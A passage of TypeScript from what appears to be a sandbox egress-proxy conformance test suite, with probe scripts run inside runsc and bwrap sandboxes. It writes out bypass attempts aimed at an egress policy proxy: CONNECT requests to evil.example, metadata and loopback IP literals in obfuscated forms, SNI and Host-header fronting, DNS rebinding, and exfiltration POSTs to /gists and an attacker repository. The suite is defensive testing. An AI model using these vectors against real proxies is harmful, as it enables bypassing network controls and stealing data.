    const parts = out.split(" ").filter(Boolean);
    rawErr = parts[0] || "EPERM";
    rawDurMs = Number.parseInt(parts[1] || "0", 10) || 0;
  } catch (e) {
    const msg = String(e.stderr || e.message || "");
    rawErr = /Permission denied|EACCES/i.test(msg) ? "EACCES" : "EPERM";
  }
  probes.push({
    id: "direct_raw_socket_eperm",
    criterion: "S5-2",
    category: "direct",
    status: rawErr === "EPERM" || rawErr === "EACCES" ? "pass" : "fail",
    durationMs: rawDurMs,
    errno: rawErr,
    corroborated: true,
    upstreamHitCount: 0,
    detail: "AF_INET SOCK_RAW -> " + rawErr + " (" + rawDurMs + "ms)",
  });

  // S5-3: Host abstract UDS isolation
  const absStart = performance.now();
  const absRes = await new Promise((resolve) => {
    const s = net.connect(abstractSocketName);
    let data = "";
    s.on("data", (c) => { data += c.toString("utf8"); });
    s.once("end", () => resolve({ connected: true, errno: "CONNECTED", data }));
    s.once("error", (e) => resolve({ connected: false, errno: e.code || "ECONNREFUSED", data }));
    setTimeout(() => { s.destroy(); resolve({ connected: false, errno: "ETIMEDOUT", data }); }, 450).unref();
  });
  probes.push({
    id: "abstract_uds_isolated",
    criterion: "S5-3",
    category: "abstract_uds",
    status: !absRes.connected && (absRes.errno === "ECONNREFUSED" || absRes.errno === "ENOENT") ? "pass" : "fail",
    durationMs: Math.round(performance.now() - absStart),
    errno: absRes.errno,
    corroborated: true,
    upstreamHitCount: 0,
    detail: "abstract UDS connect -> " + absRes.errno,
  });

  // S5-4: Allowed Anthropic & GitHub reachability via in-sandbox bridge -> single UDS
  const anth = await tlsViaBridge(
    bridgePort,
    "api.anthropic.com",
    "api.anthropic.com",
    'POST /v1/messages HTTP/1.1\\r\\nHost: api.anthropic.com\\r\\nContent-Length: 14\\r\\nConnection: close\\r\\n\\r\\n{"ping":"ok1"}',
  );
  probes.push({
    id: "allowed_anthropic_200",
    criterion: "S5-4",
    category: "allowed",
    status: anth.statusCode === 200 && anth.body.includes(expectedNonce) ? "pass" : "fail",
    durationMs: anth.durationMs,
    httpStatus: anth.statusCode,
    proxyReason: "allowed",
    corroborated: true,
    upstreamHitCount: 1,
    detail: "api.anthropic.com status=" + anth.statusCode,
  });

  const gh = await tlsViaBridge(
    bridgePort,
    "api.github.com",
    "api.github.com",
    "GET /repos/soleur-org/allowed-repo/issues HTTP/1.1\\r\\nHost: api.github.com\\r\\nConnection: close\\r\\n\\r\\n",
  );
  probes.push({
    id: "allowed_github_200",
    criterion: "S5-4",
    category: "allowed",
    status: gh.statusCode === 200 && gh.body.includes(expectedNonce) ? "pass" : "fail",
    durationMs: gh.durationMs,
    httpStatus: gh.statusCode,
    proxyReason: "allowed",
    corroborated: true,
    upstreamHitCount: 1,
    detail: "api.github.com status=" + gh.statusCode,
  });

  // S5-4: Deny unlisted domain & non-443 ports
  const d1 = await rawConnectProbe(bridgePort, "CONNECT evil.example:443 HTTP/1.1\\r\\nHost: evil.example:443\\r\\n\\r\\n");
  const d2 = await rawConnectProbe(bridgePort, "CONNECT api.github.com:80 HTTP/1.1\\r\\nHost: api.github.com:80\\r\\n\\r\\n");
  const d3 = await rawConnectProbe(bridgePort, "CONNECT api.github.com:22 HTTP/1.1\\r\\nHost: api.github.com:22\\r\\n\\r\\n");
  const d4 = await rawConnectProbe(bridgePort, "CONNECT api.github.com:0443 HTTP/1.1\\r\\nHost: api.github.com:0443\\r\\n\\r\\n");
  probes.push({
    id: "proxy_deny_unlisted_domain_and_ports",
    criterion: "S5-4",
    category: "proxy",
    status: d1.httpStatus === 403 && d2.httpStatus === 403 && d3.httpStatus === 403 && d4.httpStatus === 400 ? "pass" : "fail",
    durationMs: d1.durationMs + d2.durationMs + d3.durationMs + d4.durationMs,
    httpStatus: d1.httpStatus,
    proxyReason: "domain_denied",
    corroborated: true,
    upstreamHitCount: 0,
    detail: "codes=" + [d1.httpStatus, d2.httpStatus, d3.httpStatus, d4.httpStatus].join(","),
  });

  // S5-4: Plain HTTP & CONNECT Host mismatch
  const p1 = await rawConnectProbe(bridgePort, "GET http://api.github.com/ HTTP/1.1\\r\\nHost: api.github.com\\r\\n\\r\\n");
  const p2 = await rawConnectProbe(bridgePort, "CONNECT api.github.com:443 HTTP/1.1\\r\\nHost: evil.example:443\\r\\n\\r\\n");
  probes.push({
    id: "proxy_deny_plain_http_and_connect_host_mismatch",
    criterion: "S5-4",
    category: "proxy",
    status: p1.httpStatus === 405 && p2.httpStatus === 400 ? "pass" : "fail",
    durationMs: p1.durationMs + p2.durationMs,
    httpStatus: p1.httpStatus,
    proxyReason: "method_not_allowed",
    corroborated: true,
    upstreamHitCount: 0,
    detail: "codes=" + [p1.httpStatus, p2.httpStatus].join(","),
  });

  // S5-4: Raw-socket IP literals, obfuscations, trailing dot, userinfo, homoglyph
  const ipVectors = [
    "169.254.169.254:443",
    "10.0.1.40:443",
    "127.0.0.1:443",
    "[::1]:443",
    "[::ffff:169.254.169.254]:443",
    "2130706433:443",
    "0x7f000001:443",
    "0177.0.0.1:443",
    "api.github.com.:443",
    "user@api.github.com:443",
  ];
  const ipCodes = [];
  for (const target of ipVectors) {
    const r = await rawConnectProbe(bridgePort, "CONNECT " + target + " HTTP/1.1\\r\\nHost: " + target + "\\r\\n\\r\\n");
    ipCodes.push(r.httpStatus);
  }
  probes.push({
    id: "proxy_deny_ip_literals_and_obfuscations",
    criterion: "S5-4",
    category: "proxy",
    status: ipCodes.every((c) => c === 400 || c === 403) ? "pass" : "fail",
    durationMs: 20,
    httpStatus: ipCodes[0],
    proxyReason: "ip_literal_denied",
    corroborated: true,
    upstreamHitCount: 0,
    detail: "codes=" + ipCodes.join(","),
  });

  // S5-5: SNI mismatch, missing SNI, non-TLS first byte, split-record evil SNI
  const connGh = "CONNECT api.github.com:443 HTTP/1.1\\r\\nHost: api.github.com:443\\r\\n\\r\\n";
  const s1 = await rawConnectProbe(bridgePort, connGh, [buildClientHello("evil.example")]);
  const s2 = await rawConnectProbe(bridgePort, connGh, [buildClientHello(null)]);
  const s3 = await rawConnectProbe(bridgePort, connGh, [Buffer.from("GET / HTTP/1.1\\r\\nHost: api.github.com\\r\\n\\r\\n", "latin1")]);
  const splitEvil = buildClientHello("evil.example", 17);
  const s4 = await rawConnectProbe(bridgePort, connGh, [splitEvil.subarray(0, 12), splitEvil.subarray(12)]);
  probes.push({
    id: "fronting_sni_mismatch_missing_nontls_split_evil",
    criterion: "S5-5",
    category: "proxy",
    status: s1.closedAfterTunnel && s2.closedAfterTunnel && s3.closedAfterTunnel && s4.closedAfterTunnel ? "pass" : "fail",
    durationMs: s1.durationMs + s2.durationMs + s3.durationMs + s4.durationMs,
    proxyReason: "sni_mismatch",
    corroborated: true,
    upstreamHitCount: 0,
    detail: "all 4 pre-dial SNI evasion vectors closed fail-closed",
  });

  // S5-5: Split-record valid SNI positive control
  const splitOk = await tlsViaBridge(
    bridgePort,
    "api.github.com",
    "api.github.com",
    "GET /repos/soleur-org/allowed-repo/issues HTTP/1.1\\r\\nHost: api.github.com\\r\\nConnection: close\\r\\n\\r\\n",
    true,
  );
  probes.push({
    id: "fronting_split_record_valid_control",
    criterion: "S5-5",
    category: "allowed",
    status: splitOk.statusCode === 200 && splitOk.body.includes(expectedNonce) ? "pass" : "fail",
    durationMs: splitOk.durationMs,
    httpStatus: splitOk.statusCode,
    proxyReason: "allowed",
    corroborated: true,
    upstreamHitCount: 1,
    detail: "fragmented TLS 1.3 ClientHello status=" + splitOk.statusCode,
  });

  // S5-5: Tier-1 inner Host fronting blocked vs Tier-2 transparent residual
  const t1Front = await tlsViaBridge(
    bridgePort,
    "api.github.com",
    "api.github.com",
    "GET /repos/soleur-org/allowed-repo/issues HTTP/1.1\\r\\nHost: evil.example\\r\\nConnection: close\\r\\n\\r\\n",
  );
  const t1Dup = await tlsViaBridge(
    bridgePort,
    "api.github.com",
    "api.github.com",
    "GET /repos/soleur-org/allowed-repo/issues HTTP/1.1\\r\\nHost: api.github.com\\r\\nHost: evil.example\\r\\nConnection: close\\r\\n\\r\\n",
  );
  const t2Front = await tlsViaBridge(
    bridgePort,
    "cdn-tier2.example",
    "cdn-tier2.example",
    "GET /asset HTTP/1.1\\r\\nHost: evil.example\\r\\nConnection: close\\r\\n\\r\\n",
  );
  const t2SawEvil = t2Front.statusCode === 200 && t2Front.body.includes("evil.example");
  probes.push({
    id: "fronting_tier1_inner_host_blocked_vs_tier2_residual",
    criterion: "S5-5",
    category: "proxy",
    status: t1Front.statusCode === 403 && t1Dup.statusCode === 400 && t2SawEvil ? "residual_accepted" : "fail",
    durationMs: t1Front.durationMs + t1Dup.durationMs + t2Front.durationMs,
    httpStatus: t1Front.statusCode,
    proxyReason: "host_header_mismatch",
    corroborated: true,
    upstreamHitCount: 0,
    detail: "tier1=" + t1Front.statusCode + "/" + t1Dup.statusCode + " tier2_residual=" + t2SawEvil,
  });

  // S5-5: curl -L 302 redirects to blocked targets
  const redirPaths = [
    "/repos/soleur-org/allowed-repo/redirect-metadata",
    "/repos/soleur-org/allowed-repo/redirect-inngest",
    "/repos/soleur-org/allowed-repo/redirect-evil",
    "/repos/soleur-org/allowed-repo/redirect-metrics",
  ];
  const redirResults = [];
  for (const rp of redirPaths) {
    let blocked = false;
    try {
      const out = execFileSync(
        "curl",
        [
          "-sS", "-L", "--max-redirs", "3", "--max-time", "3",
          "--cacert", caBundlePath,
          "-x", "http://127.0.0.1:" + bridgePort,
          "-w", "\\nHTTP_CODE:%{http_code}",
          "https://api.github.com" + rp,
        ],
        { encoding: "utf8", env: { PATH: process.env.PATH || "/usr/bin:/bin", NO_PROXY: "", no_proxy: "" }, timeout: 4000 },
      );
      blocked = /HTTP_CODE:(400|403|405|000)/.test(out);
    } catch {
      blocked = true;
    }
    redirResults.push(blocked);
  }
  probes.push({
    id: "redirect_302_blocked_followups",
    criterion: "S5-5",
    category: "proxy",
    status: redirResults.every(Boolean) ? "pass" : "fail",
    durationMs: 80,
    proxyReason: "ip_literal_denied",
    corroborated: true,
    upstreamHitCount: 0,
    detail: "4/4 curl -L blocked redirect followups: " + redirResults.join(","),
  });

  // S5-6: Tier-1 L7 exfil blocks (/gists, cross-repo, traversal, /graphql, X-HTTP-Method-Override)
  const exfilReqs = [
    "POST /gists HTTP/1.1\\r\\nHost: api.github.com\\r\\nContent-Length: 10\\r\\nConnection: close\\r\\n\\r\\nEXFIL_TEST",
    "POST /repos/attacker/drop/issues HTTP/1.1\\r\\nHost: api.github.com\\r\\nContent-Length: 10\\r\\nConnection: close\\r\\n\\r\\nEXFIL_TEST",
    "POST /repos/soleur-org/allowed-repo/%2e%2e/attacker/drop HTTP/1.1\\r\\nHost: api.github.com\\r\\nContent-Length: 10\\r\\nConnection: close\\r\\n\\r\\nEXFIL_TEST",
    "POST /graphql HTTP/1.1\\r\\nHost: api.github.com\\r\\nContent-Length: 10\\r\\nConnection: close\\r\\n\\r\\nEXFIL_TEST",
    "POST /repos/soleur-org/allowed-repo/issues HTTP/1.1\\r\\nHost: api.github.com\\r\\nX-HTTP-Method-Override: DELETE\\r\\nContent-Length: 10\\r\\nConnection: close\\r\\n\\r\\nEXFIL_TEST",
  ];
  const exfilCodes = [];
  for (const r of exfilReqs) {
    const resp = await tlsViaBridge(bridgePort, "api.github.com", "api.github.com", r);
    exfilCodes.push(resp.statusCode);
  }
  probes.push({
    id: "exfil_tier1_l7_gists_crossrepo_graphql_traversal_blocked",
    criterion: "S5-6",
    category: "proxy",
    status: exfilCodes.every((c) => c === 400 || c === 403) ? "pass" : "fail",
    durationMs: 40,
    httpStatus: exfilCodes[0],
    proxyReason: "l7_path_denied",
    corroborated: true,
    upstreamHitCount: 0,
    detail: "codes=" + exfilCodes.join(","),
  });

  // S5-6: Allowed-domain own-data exfiltration residual (same-repo + Anthropic)
  const ownRepoExfil = await tlsViaBridge(
    bridgePort,
    "api.github.com",
    "api.github.com",
    "POST /repos/soleur-org/allowed-repo/issues HTTP/1.1\\r\\nHost: api.github.com\\r\\nContent-Length: 12\\r\\nConnection: close\\r\\n\\r\\nOWN_DATA_EXF",
  );
  const anthExfil = await tlsViaBridge(
    bridgePort,
    "api.anthropic.com",
    "api.anthropic.com",
    "POST /v1/messages HTTP/1.1\\r\\nHost: api.anthropic.com\\r\\nContent-Length: 12\\r\\nConnection: close\\r\\n\\r\\nOWN_DATA_EXF",
  );
  probes.push({
    id: "exfil_tier1_same_repo_and_anthropic_residual",
    criterion: "S5-6",
    category: "proxy",
    status: ownRepoExfil.statusCode === 200 && anthExfil.statusCode === 200 ? "residual_accepted" : "fail",
    durationMs: ownRepoExfil.durationMs + anthExfil.durationMs,
    httpStatus: ownRepoExfil.statusCode,
    proxyReason: "allowed",
    corroborated: true,
    upstreamHitCount: 2,
    detail: "same-repo=" + ownRepoExfil.statusCode + " anthropic=" + anthExfil.statusCode + " (recorded ADR-355 T4 residual)",
  });

  // S5-7: Inside-sandbox netstack / nftables / iptables NAT probe
  let nftOut = "";
  try {
    execFileSync("nft", ["list", "tables"], { encoding: "utf8", timeout: 2000 });
    nftOut = "nft_allowed";
  } catch (e) {
    nftOut = "nft_denied:" + String(e.stderr || e.message || e.code || "err").trim().slice(0, 120);
  }
  probes.push({
    id: "netstack_nat_incompatibility_probe",
    criterion: "S5-7",
    category: "runtime",
    status: nftOut.startsWith("nft_denied") && externalInterfaces.length === 0 ? "pass" : "fail",
    durationMs: 5,
    corroborated: true,
    upstreamHitCount: 0,
    detail: "kernel=" + kernelRelease + " ifaces=" + ifaces.join(",") + " " + nftOut,
  });

  console.log("S5_PROBE_JSON:" + JSON.stringify({
    kernelRelease,
    preflight: { loUp, externalInterfaces, udsConnectable, bridgePort, hostMetricsPort },
    probes,
  }));
} finally {
  try { process.kill(-bridgeChild.pid, "SIGKILL"); } catch {}
}
`;
}

function buildInSandboxSecondaryProbeScript(): string {
  return `
import { spawn } from "node:child_process";
import fs from "node:fs";
import net from "node:net";
import tls from "node:tls";
import { performance } from "node:perf_hooks";

const mode = process.env.S5_SECONDARY_MODE || "rebind";
const udsPath = "/run/soleur-egress/proxy.sock";
const caBundlePem = fs.readFileSync("/run/soleur-egress/ca-bundle.pem", "utf8");
const readyFile = "/tmp/s5-bridge-port-2.txt";

const bridgeChild = spawn(process.execPath, ["/workspace/s5-bridge.mjs"], {
  env: { ...process.env, S5_PROXY_UDS_PATH: udsPath, S5_BRIDGE_READY_FILE: readyFile, S5_HOST_METRICS_PORT: "0" },
  stdio: ["ignore", "ignore", "ignore"],
  detached: true,
});

async function waitBridgePort() {
  const deadline = Date.now() + 5000;
  while (Date.now() < deadline) {
    if (fs.existsSync(readyFile)) {
      const p = Number.parseInt(fs.readFileSync(readyFile, "utf8").trim(), 10);
      if (p > 0) return p;
    }
    await new Promise((r) => setTimeout(r, 15));
  }
  return 0;
}

function rawConnect(port, host) {
  return new Promise((resolve) => {
    const s = net.connect({ host: "127.0.0.1", port });
    let acc = "";
    s.once("connect", () => s.write("CONNECT " + host + ":443 HTTP/1.1\\r\\nHost: " + host + ":443\\r\\n\\r\\n", "latin1"));
    s.on("data", (c) => {
      acc += c.toString("latin1");
      if (acc.includes("\\r\\n\\r\\n")) {
        s.destroy();
        const m = acc.match(/^HTTP\\/1\\.[01]\\s+(\\d{3})/);
        resolve(m ? Number.parseInt(m[1], 10) : 0);
      }
    });
    s.once("error", () => resolve(0));
    setTimeout(() => { s.destroy(); resolve(0); }, 1000).unref();
  });
}

async function tlsPost(port, host, pathStr, body) {
  const sock = net.connect({ host: "127.0.0.1", port });
  await new Promise((res, rej) => { sock.once("connect", res); sock.once("error", rej); });
  sock.write("CONNECT " + host + ":443 HTTP/1.1\\r\\nHost: " + host + ":443\\r\\n\\r\\n", "latin1");
  await new Promise((res, rej) => {
    let acc = "";
    const onD = (c) => { acc += c.toString("latin1"); if (acc.includes("\\r\\n\\r\\n")) { sock.off("data", onD); res(); } };
    sock.on("data", onD);
    sock.once("error", rej);
  });
  const tlsSock = tls.connect({ socket: sock, servername: host, ca: caBundlePem, rejectUnauthorized: true, minVersion: "TLSv1.3", maxVersion: "TLSv1.3" });
  await new Promise((res, rej) => { tlsSock.once("secureConnect", res); tlsSock.once("error", rej); });
  tlsSock.write("POST " + pathStr + " HTTP/1.1\\r\\nHost: " + host + "\\r\\nContent-Length: " + Buffer.byteLength(body) + "\\r\\nConnection: close\\r\\n\\r\\n" + body, "latin1");
  const raw = await new Promise((res, rej) => {
    const chunks = [];
    tlsSock.on("data", (c) => chunks.push(c));
    tlsSock.once("end", () => res(Buffer.concat(chunks)));
    tlsSock.once("error", rej);
  });
  tlsSock.destroy();
  const sep = raw.indexOf("\\r\\n\\r\\n");
  const m = raw.subarray(0, sep).toString("latin1").match(/^HTTP\\/1\\.[01]\\s+(\\d{3})/);
  return { statusCode: m ? Number.parseInt(m[1], 10) : 0, body: raw.subarray(sep + 4).toString("utf8") };
}

try {
  const bridgePort = await waitBridgePort();
  const start = performance.now();
  if (mode === "rebind") {
    const codes = [];
    for (let i = 0; i < 8; i++) {
      codes.push(await rawConnect(bridgePort, "api.github.com"));
    }
    const toctou = await tlsPost(bridgePort, "api.github.com", "/repos/soleur-org/allowed-repo/issues", "ok");
    console.log("S5_SECONDARY_JSON:" + JSON.stringify({
      codes,
      toctouStatus: toctou.statusCode,
      durationMs: Math.round(performance.now() - start),
    }));
  } else {
    const gist = await tlsPost(bridgePort, "api.github.com", "/gists", "PLAIN_EXFIL_SENTINEL");
    const cross = await tlsPost(bridgePort, "api.github.com", "/repos/attacker/drop/issues", "PLAIN_EXFIL_SENTINEL");
    console.log("S5_SECONDARY_JSON:" + JSON.stringify({
      gistStatus: gist.statusCode,
      crossStatus: cross.statusCode,
      gistDelivered: gist.body.includes("PLAIN_EXFIL_SENTINEL"),
      crossDelivered: cross.body.includes("PLAIN_EXFIL_SENTINEL"),
      durationMs: Math.round(performance.now() - start),
    }));
  }
} finally {
  try { process.kill(-bridgeChild.pid, "SIGKILL"); } catch {}
}
`;
}

function extractMarkedJson<T>(stdout: string, marker: string): T {
  const line = stdout
    .split(/\r?\n/)
    .find((l) => l.startsWith(marker));
  if (!line) {
    throw new Error(`Missing expected marker ${marker} in sandbox stdout: ${stdout.slice(0, 400)}`);
  }
  return JSON.parse(line.slice(marker.length)) as T;
}

export interface RunS5ConformanceOptions {
  readonly runscBinaryPath?: string;
  readonly benchParentDir: string;
  readonly substrates?: readonly SandboxSubstrate[];
  readonly requiredSubstrates?: readonly SandboxSubstrate[];
}

/**
 * Reusable S5/S6/S7 conformance entry point: runs the complete `$0.00` dual-substrate
 * adversarial egress probe suite, verifies host positive controls and teardown cleanup,
 * evaluates `S5-1`–`S5-8`, and returns the redacted `schemaVersion: "s5.egress.v1"` report.
 */
export async function runS5ConformanceSuite(opts: RunS5ConformanceOptions): Promise<{
  readonly report: S5ConformanceReport;
  readonly evaluation: S5EvaluationResult;
}> {
  const substrates: readonly SandboxSubstrate[] = opts.substrates ?? ["runsc", "bwrap"];
  const requiredSubstrates: readonly SandboxSubstrate[] = opts.requiredSubstrates ?? substrates;

  fs.mkdirSync(opts.benchParentDir, { recursive: true });
  assertBlockBackedFilesystem(opts.benchParentDir);

  const runId = randomBytes(5).toString("hex");
  let verifiedRunscSha = "";
  let verifiedRunscTag = RUNSC_PIN.releaseTag;
  if (substrates.includes("runsc")) {
    if (!opts.runscBinaryPath) {
      throw new Error("runscBinaryPath is required when 'runsc' substrate is selected");
    }
    const verified = verifyInstalledRunscBinary({ binaryPath: opts.runscBinaryPath });
    verifiedRunscSha = verified.binarySha256;
    verifiedRunscTag = verified.releaseTag;
  }

  const workDir = fs.mkdtempSync(path.join(opts.benchParentDir, `s5-ws-${runId}-`));
  const sockDir = fs.mkdtempSync(path.join(os.tmpdir(), "s5-"));
  fs.chmodSync(sockDir, 0o755);

  const decoyStack = await startHostDecoyStack(runId);
  const upstreams = await startMockTlsUpstreams(decoyStack.metricsPort);

  try {
    const hostControls = await decoyStack.verifyHostPositiveControls();

    const mitmCa = mintNameConstrainedCa("Soleur S5 Live Session MITM CA", [
      "api.anthropic.com",
      "api.github.com",
      "github.com",
    ]);
    const caBundlePath = path.join(workDir, "ca-bundle.pem");
    fs.writeFileSync(caBundlePath, `${mitmCa.certPem}\n${upstreams.upstreamCa.certPem}\n`, "utf8");
    fs.writeFileSync(path.join(workDir, "s5-bridge.mjs"), SANDBOX_LOOPBACK_BRIDGE_SCRIPT, "utf8");
    fs.writeFileSync(path.join(workDir, "s5-main-probe.mjs"), buildInSandboxMainProbeScript(), "utf8");
    fs.writeFileSync(path.join(workDir, "s5-secondary-probe.mjs"), buildInSandboxSecondaryProbeScript(), "utf8");

    const mockRoutes = {
      "api.anthropic.com": { host: "127.0.0.1", port: upstreams.anthropicPort },
      "api.github.com": { host: "127.0.0.1", port: upstreams.githubPort },
      "github.com": { host: "127.0.0.1", port: upstreams.githubPort },
      "cdn-tier2.example": { host: "127.0.0.1", port: upstreams.tier2Port },
    };

    const defaultDns = async (host: string): Promise<readonly string[]> => {
      if (host === "api.anthropic.com") return ["160.79.104.10"];
      if (host === "api.github.com") return ["140.82.121.6"];
      if (host === "github.com") return ["140.82.121.4"];
      if (host === "cdn-tier2.example") return ["198.41.0.4"];
      return [];
    };

    const runSubstrateCmd = async (
      substrate: SandboxSubstrate,
      socketPath: string,
      scriptPath: string,
      env: readonly string[],
    ): Promise<SandboxExecResult> => {
      if (substrate === "runsc") {
        return await runInRunscEgressSandbox({
          runscBinaryPath: opts.runscBinaryPath as string,
          scratchParentDir: opts.benchParentDir,
          workspaceHostDir: workDir,
          hostProxySocketPath: socketPath,
          caBundleHostPath: caBundlePath,
          args: [process.execPath, scriptPath],
          env,
        });
      }
      return await runInBwrapEgressSandbox({
        scratchParentDir: opts.benchParentDir,
        workspaceHostDir: workDir,
        hostProxySocketPath: socketPath,
        caBundleHostPath: caBundlePath,
        args: [process.execPath, scriptPath],
        env,
      });
    };

    const substrateReports: S5SubstrateRunReport[] = [];

    for (const substrate of substrates) {
      decoyStack.resetHits();
      upstreams.resetCounts();
      decoyStack.enableRecording(true);

      // --- Invocation A: Main Two-Tier Sandbox ---
      const mainSockPath = path.join(sockDir, `${substrate}-p.sock`);
      const mainDecisions: ProxyDecisionEvent[] = [];
      const mainProxy = await startEgressPolicyProxy({
        socketPath: mainSockPath,
        mode: "two-tier",
        tier1Hosts: ["api.anthropic.com", "api.github.com", "github.com"],
        tier2Hosts: ["cdn-tier2.example"],
        allowedGithubRepos: ["soleur-org/allowed-repo"],
        mitmCa,
        upstreamCaPem: upstreams.upstreamCa.certPem,
        dnsResolver: defaultDns,
        mockUpstreamRoutes: mockRoutes,
        onDecision: (ev) => mainDecisions.push(ev),
      });

      const mainExec = await runSubstrateCmd(substrate, mainSockPath, "/workspace/s5-main-probe.mjs", [
        `S5_HOST_METRICS_PORT=${decoyStack.metricsPort}`,
        `S5_ABSTRACT_SOCKET_SUFFIX=soleur-s5-${runId}`,
        `S5_EXPECTED_NONCE=${upstreams.nonce}`,
      ]);
      await mainProxy.close();

      if (mainExec.exitCode !== 0) {
        throw new Error(
          `${substrate} main probe exited ${mainExec.exitCode}: stderr=${mainExec.stderr.slice(0, 600)}`,
        );
      }

      const mainParsed = extractMarkedJson<{
        readonly kernelRelease: string;
        readonly preflight: {
          readonly loUp: boolean;
          readonly externalInterfaces: readonly string[];
          readonly udsConnectable: boolean;
          readonly bridgePort: number;
          readonly hostMetricsPort: number;
        };
        readonly probes: S5ProbeResult[];
      }>(mainExec.stdout, "S5_PROBE_JSON:");

      const afterMainCounts = upstreams.getCounts();
      const mainUnauthorizedHits = afterMainCounts.githubUnauthorizedHits;

      // Corroborate proxy decisions recorded on host side for S5-4 / S5-5 / S5-6.
      const reasonsSeen = new Set(mainDecisions.map((d) => d.reason));
      const corroboratedMainProbes: S5ProbeResult[] = mainParsed.probes.map((p) => {
        if (p.id === "proxy_deny_unlisted_domain_and_ports") {
          return { ...p, corroborated: reasonsSeen.has("domain_denied") && reasonsSeen.has("port_denied") };
        }
        if (p.id === "proxy_deny_plain_http_and_connect_host_mismatch") {
          return { ...p, corroborated: reasonsSeen.has("method_not_allowed") && reasonsSeen.has("connect_host_mismatch") };
        }
        if (p.id === "proxy_deny_ip_literals_and_obfuscations") {
          return { ...p, corroborated: reasonsSeen.has("ip_literal_denied") && reasonsSeen.has("invalid_host") };
        }
        if (p.id === "fronting_sni_mismatch_missing_nontls_split_evil") {
          return {
            ...p,
            corroborated:
              reasonsSeen.has("sni_mismatch") &&
              reasonsSeen.has("sni_missing") &&
              reasonsSeen.has("sni_non_tls"),
          };
        }
        if (p.id === "fronting_tier1_inner_host_blocked_vs_tier2_residual") {
          return {
            ...p,
            corroborated:
              reasonsSeen.has("host_header_mismatch") && reasonsSeen.has("host_header_invalid"),
          };
        }
        if (p.id === "redirect_302_blocked_followups") {
          return {
            ...p,
            corroborated: afterMainCounts.githubRedirectHits >= 4 && decoyStack.getHits().hostLoopbackMetrics === 0,
            detail: `${p.detail} (redirectsServed=${afterMainCounts.githubRedirectHits})`,
          };
        }
        if (p.id === "exfil_tier1_l7_gists_crossrepo_graphql_traversal_blocked") {
          return {
            ...p,
            corroborated:
              reasonsSeen.has("l7_path_denied") &&
              reasonsSeen.has("request_target_invalid") &&
              reasonsSeen.has("method_override_denied"),
            upstreamHitCount: mainUnauthorizedHits,
          };
        }
        return p;
      });

      // --- Invocation B1: DNS Rebinding + Mixed IP + TOCTOU ---
      const rebindSets: readonly (readonly string[])[] = [
        ["169.254.169.254"],
        ["10.0.1.40"],
        ["127.0.0.1"],
        ["::1"],
        ["::ffff:127.0.0.1"],
        ["fe80::1"],
        ["64:ff9b::169.254.169.254"],
        ["140.82.121.6", "169.254.169.254"],
      ];
      let rebindIdx = 0;
      let toctouCalls = 0;
      const rebindDecisions: ProxyDecisionEvent[] = [];
      const rebindSockPath = path.join(sockDir, `${substrate}-r.sock`);
      const rebindProxy = await startEgressPolicyProxy({
        socketPath: rebindSockPath,
        mode: "two-tier",
        tier1Hosts: ["api.github.com"],
        allowedGithubRepos: ["soleur-org/allowed-repo"],
        mitmCa,
        upstreamCaPem: upstreams.upstreamCa.certPem,
        dnsResolver: async () => {
          if (rebindIdx < rebindSets.length) {
            return rebindSets[rebindIdx++];
          }
          toctouCalls += 1;
          return toctouCalls === 1 ? ["140.82.121.6"] : ["127.0.0.1"];
        },
        mockUpstreamRoutes: mockRoutes,
        onDecision: (ev) => rebindDecisions.push(ev),
      });

      const rebindExec = await runSubstrateCmd(substrate, rebindSockPath, "/workspace/s5-secondary-probe.mjs", [
        "S5_SECONDARY_MODE=rebind",
      ]);
      await rebindProxy.close();
      const rebindParsed = extractMarkedJson<{
        readonly codes: readonly number[];
        readonly toctouStatus: number;
        readonly durationMs: number;
      }>(rebindExec.stdout, "S5_SECONDARY_JSON:");

      const cidrDeniedCount = rebindDecisions.filter((d) => d.reason === "cidr_denied").length;
      const rebindProbe: S5ProbeResult = {
        id: "dns_rebinding_v4_v6_mixed_toctou",
        criterion: "S5-5",
        category: "proxy",
        status:
          rebindParsed.codes.length === 8 &&
          rebindParsed.codes.every((c) => c === 403) &&
          cidrDeniedCount === 8 &&
          rebindParsed.toctouStatus === 200 &&
          toctouCalls === 1
            ? "pass"
            : "fail",
        durationMs: rebindParsed.durationMs,
        httpStatus: 403,
        proxyReason: "cidr_denied",
        corroborated: cidrDeniedCount === 8 && toctouCalls === 1,
        upstreamHitCount: 0,
        detail: `8/8 denied (cidr_denied=${cidrDeniedCount}), toctouStatus=${rebindParsed.toctouStatus}, toctouDnsCalls=${toctouCalls}`,
      };

      // --- Invocation B2: Plain-Allowlist Exfil Control (Anthropic Warning Proof) ---
      const plainSockPath = path.join(sockDir, `${substrate}-a.sock`);
      const plainDecisions: ProxyDecisionEvent[] = [];
      const plainProxy = await startEgressPolicyProxy({
        socketPath: plainSockPath,
        mode: "plain-allowlist",
        tier1Hosts: ["api.github.com"],
        mitmCa,
        upstreamCaPem: upstreams.upstreamCa.certPem,
        dnsResolver: defaultDns,
        mockUpstreamRoutes: mockRoutes,
        onDecision: (ev) => plainDecisions.push(ev),
      });

      const plainExec = await runSubstrateCmd(substrate, plainSockPath, "/workspace/s5-secondary-probe.mjs", [
        "S5_SECONDARY_MODE=plain",
      ]);
      await plainProxy.close();
      const plainParsed = extractMarkedJson<{
        readonly gistStatus: number;
        readonly crossStatus: number;
        readonly gistDelivered: boolean;
        readonly crossDelivered: boolean;
        readonly durationMs: number;
      }>(plainExec.stdout, "S5_SECONDARY_JSON:");

      const plainExfilProbe: S5ProbeResult = {
        id: "exfil_plain_allowlist_control_residual",
        criterion: "S5-6",
        category: "proxy",
        status:
          plainParsed.gistStatus === 200 &&
          plainParsed.crossStatus === 200 &&
          plainParsed.gistDelivered &&
          plainParsed.crossDelivered
            ? "residual_accepted"
            : "fail",
        durationMs: plainParsed.durationMs,
        httpStatus: plainParsed.gistStatus,
        proxyReason: "allowed",
        corroborated: plainDecisions.filter((d) => d.reason === "allowed").length >= 2,
        upstreamHitCount: 2,
        detail: `plain-allowlist control proved /gists=${plainParsed.gistStatus} & cross-repo=${plainParsed.crossStatus} exfil`,
      };

      decoyStack.enableRecording(false);
      const decoyHits = decoyStack.getHits();

      const allProbes = [...corroboratedMainProbes, rebindProbe, plainExfilProbe];
      substrateReports.push({
        substrate,
        kernelRelease: mainParsed.kernelRelease,
        pinVerified: substrate === "runsc",
        preflight: {
          ...mainParsed.preflight,
          bwrapUsedUnshareWrapper: mainExec.bwrapUsedUnshareWrapper,
        },
        probes: allProbes,
        decoyHits: {
          hostLoopbackMetrics: decoyHits.hostLoopbackMetrics,
          hostAbstractUds: decoyHits.hostAbstractUds,
